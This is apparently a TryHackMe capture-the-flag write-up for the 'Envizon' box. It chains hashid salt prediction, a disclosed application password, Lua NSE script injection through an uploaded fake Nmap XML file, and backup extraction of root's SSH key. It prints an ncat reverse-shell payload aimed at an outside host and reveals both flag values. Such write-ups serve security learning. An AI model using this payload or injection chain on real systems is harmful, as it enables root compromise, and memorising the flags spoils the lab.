# TryHackMe — Envizon

> **Hashid Salt Prediction (IDOR) | Weak Instance Password Disclosure | Nmap NSE Script Injection via File Upload | Direct RCE as Root | Backup Archive Key Recovery**

![Difficulty](https://img.shields.io/badge/Difficulty-Hard-red)
![Focus](https://img.shields.io/badge/Focus-Privilege%20Escalation-orange?style=flat-square)
![Status](https://img.shields.io/badge/Status-Completed-success?style=flat-square)

> A box built entirely around a single, self-hosted network-scanning tool: [Envizon](https://github.com/evait-security/envizon). Predicting a weakly-salted `hashid` recovers a "hidden" note containing the application's login password. From there, the scan-upload feature accepts arbitrary files, and the manual-scan feature happily injects that file's path as an Nmap NSE script argument — handing over direct root execution, since Envizon itself runs as root.

---

## 🗺️ Attack Path Summary

```
Nmap scan (22, 3000)
        │
        ▼
Envizon login page (password-only)
        │
        ▼
DirBuster → /notes/1.php reveals the hashid scheme + target note ID (380)
        │
        ▼
Predict hashid salt ("Note") → bashids -e -s "Note" -l 30 380
        │
        ▼
/notes/<predicted hashid> → real Envizon password
        │
        ▼
Login as root (Envizon admin)
        │
        ▼
Upload malicious Lua "nmap-XML" file (no validation)
        │
        ▼
Manual Scan's Nmap Parameter field → points to the uploaded file's path
        │
        ▼
Nmap loads it as an NSE script → os.execute() runs → reverse shell AS ROOT
        │
        ▼
cat /root/local.txt → FLAG 1
        │
        ▼
/etc/borgmatic/config.yaml → hardcoded backup decryption password
        │
        ▼
borgmatic extract → recovers root's id_ed25519 private key
        │
        ▼
ssh -i id_ed25519 root@target → clean root shell
        │
        ▼
cat root.txt → FLAG 2
```

---

## 1. Reconnaissance — Nmap Scan

```bash
nmap -sC -sV -Pn 10.49.134.254
```

<img width="826" height="406" alt="1" src="https://github.com/user-attachments/assets/2025a707-dafe-4288-9b18-6fbce9b90abe" />

**Results:**

|   Port   |  Service |             Notes                 |
|----------|----------|-----------------------------------|
|  22/tcp  |    ssh   |  OpenSSH 7.6p1 Ubuntu 4ubuntu0.3  |
| 3000/tcp | ssl/http | TLS cert `organizationName=evait` |

---

## 2. The Envizon Login Page

```
https://10.49.134.254:3000/users/sign_in
```

<img width="734" height="783" alt="2" src="https://github.com/user-attachments/assets/37bff49f-da16-490b-8f83-08d24f2b4f65" />

Notably, the login form asks **only for a password**, no username — Envizon's default configuration has a single implicit admin account.

---

## 3. Content Discovery

Using OWASP DirBuster against the app:

<img width="758" height="528" alt="3-1" src="https://github.com/user-attachments/assets/45ad463f-f540-4a15-955b-54b474d1c0f5" />

<img width="293" height="45" alt="3-2" src="https://github.com/user-attachments/assets/f01df3da-bfb6-4b51-892b-f178ecbeaa9d" />

### Reading note #1

```
https://10.49.134.254:3000/notes/1.php
```

<img width="963" height="184" alt="3-3" src="https://github.com/user-attachments/assets/eb292872-964f-455d-86a5-85c71c6df78b" />

This is the whole vulnerability in one sentence: notes are *meant* to be accessed only via an obfuscated `hashid`, but the raw, sequential integer ID (`1`) still works directly — and the note itself names the exact gem used (`acts_as_hashids`) and the target note (`380`).

---

## 4. Predicting the Hashid

`acts_as_hashids` derives its obfuscated IDs from a **salt** and a **minimum length**. If a developer doesn't set a custom salt, the gem commonly defaults to using the **model's class name** as the salt — here, `Note`.

```bash
./bashids -e -s "Note" -l 30 380
```

<img width="730" height="493" alt="4-1" src="https://github.com/user-attachments/assets/8b1f777e-61a7-41dd-b976-de34347c0d89" />

```
y2a419eKDBLRvEYobWNpw0jnr6xlAX
```

### Reading the real note

```
https://10.49.178.3:3000/notes/y2a419eKDBLRvEYobWNpw0jnr6xlAX
```

<img width="765" height="203" alt="4-2" src="https://github.com/user-attachments/assets/ce9211cc-4140-489a-a141-c28c870eeb82" />

```
Text: Password for envizon: rE8Z*qyM!DTKNP8fGu4T3CtW*aurBQwLF
```

🔑 **Password recovered** by successfully guessing the hashid salt — no brute force required.

---

## 5. Logging In

<img width="761" height="452" alt="5" src="https://github.com/user-attachments/assets/52e15565-4091-4742-a953-80e77350a331" />

Authenticated as the implicit `root` account, with full access to Envizon's scanning features: **Groups**, **Images**, **Scan**, **Tasks**, **Reporting**.

---

## 6. Finding the RCE — Arbitrary File Upload into a Script-Injectable Field

The **Scan** section offers three tabs: *Preconfigured Scan*, *Upload nmap-XML*, and *Manual Scan*.

### Crafting a malicious payload

Instead of a real Nmap XML results file, a Lua script was prepared:

```lua
os.execute("ncat -e /bin/bash 192.168.137.77 4444")
```

<img width="581" height="65" alt="6-1" src="https://github.com/user-attachments/assets/6092f9ca-5121-4c2e-9e2c-e77d975592b5" />

### Uploading it as "nmap-XML"

<img width="577" height="249" alt="6-2" src="https://github.com/user-attachments/assets/020a30e2-fbaa-48e3-8288-cb4c3a09a27c" />

The application accepted the file with **no content or extension validation** against real Nmap XML output.

### Abusing the Manual Scan parameter field

<img width="773" height="492" alt="6-3" src="https://github.com/user-attachments/assets/f45447b7-7d66-4142-ae9d-a686c75712b3" />

The **Manual Scan** tab lets a user supply a raw string that gets passed straight to the underlying `nmap` invocation as a parameter. Nmap natively supports loading Lua-based NSE scripts via a direct file path — and Envizon does nothing to restrict what can be placed in this field, including arbitrary local file paths.

---

## 7. Exploiting the Vulnerability

### Refining the payload

<img width="592" height="77" alt="7-1" src="https://github.com/user-attachments/assets/31dc2e29-9101-4c03-b9fd-a89aa040ddfd" />

```lua
os.execute("ncat -e /bin/sh 192.168.137.77 4444")
```

### Re-uploading with a tracked scan name

<img width="694" height="312" alt="7-2" src="https://github.com/user-attachments/assets/924869b5-e717-4ec4-a6ac-1ceada074b29" />

### Pointing Manual Scan at the uploaded file

<img width="737" height="633" alt="7-3" src="https://github.com/user-attachments/assets/7d06bb8c-0ce4-4399-8226-c1823db13fcc" />

Envizon stores every upload under a predictable path (`/src/app/envizon/nmap/uploads/<name>_<n>.xml`), and happily passes that same path back into the Nmap command line as an executable script argument — Nmap reads the file's **content** as Lua (ignoring the `.xml` extension), executing the embedded `os.execute()` call.

### Catching the shell

```bash
nc -lnvp 4444
```

```
id
uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),26(tape),27(video)
```

Because the Envizon service itself runs as **root** (it needs raw-socket privileges for `nmap`), this single application vulnerability grants **immediate root code execution** — no separate privilege escalation stage required.

---

## 8. Capturing the First Flag

<img width="300" height="95" alt="8" src="https://github.com/user-attachments/assets/bfaba292-76c8-4978-b436-e691b74973cf" />

🚩 **Flag:** `7953ba7f83b3fd00279627de052bc078`

---

## 9. Going Further — Recovering Root's SSH Key from Backups

```bash
cd /etc/borgmatic
cat config.yaml
```

<img width="682" height="482" alt="9" src="https://github.com/user-attachments/assets/517936cb-38b8-4d70-904d-dee1a10335e4" />

A [BorgBackup](https://www.borgbackup.org/)/`borgmatic` configuration backs up `/root` to `/var/backup`, with the **decryption passphrase hardcoded directly in the config file**.

### Listing and extracting the backup archives

```bash
borgmatic list
borgmatic extract --archive envizon-2020-09-30T23:25:30.466049
```

<img width="938" height="408" alt="10" src="https://github.com/user-attachments/assets/0ad5635e-676c-4506-a957-7739ada3f0ac" />

The extracted archive restores a snapshot of `/root`, including its `.ssh` directory:

```bash
cd .ssh
cat id_ed25519
```

<img width="676" height="252" alt="10-2" src="https://github.com/user-attachments/assets/43f59d74-f7cd-4fe3-9a89-25d3b76966b7" />

---

## 10. Clean SSH Access as Root

<img width="759" height="519" alt="10-3" src="https://github.com/user-attachments/assets/c9724add-3069-4aa8-8d89-0d303391c79b" />

A fully interactive, legitimate root session — a cleaner and more persistent foothold than the raw reverse shell from the RCE.

---

## 11. Capturing the Root Flag

<img width="333" height="75" alt="11" src="https://github.com/user-attachments/assets/f049efb5-8865-4f35-9948-320b79d6d9a5" />

🚩 **Flag:** `40963d170c94f8325783c552e150236`

---
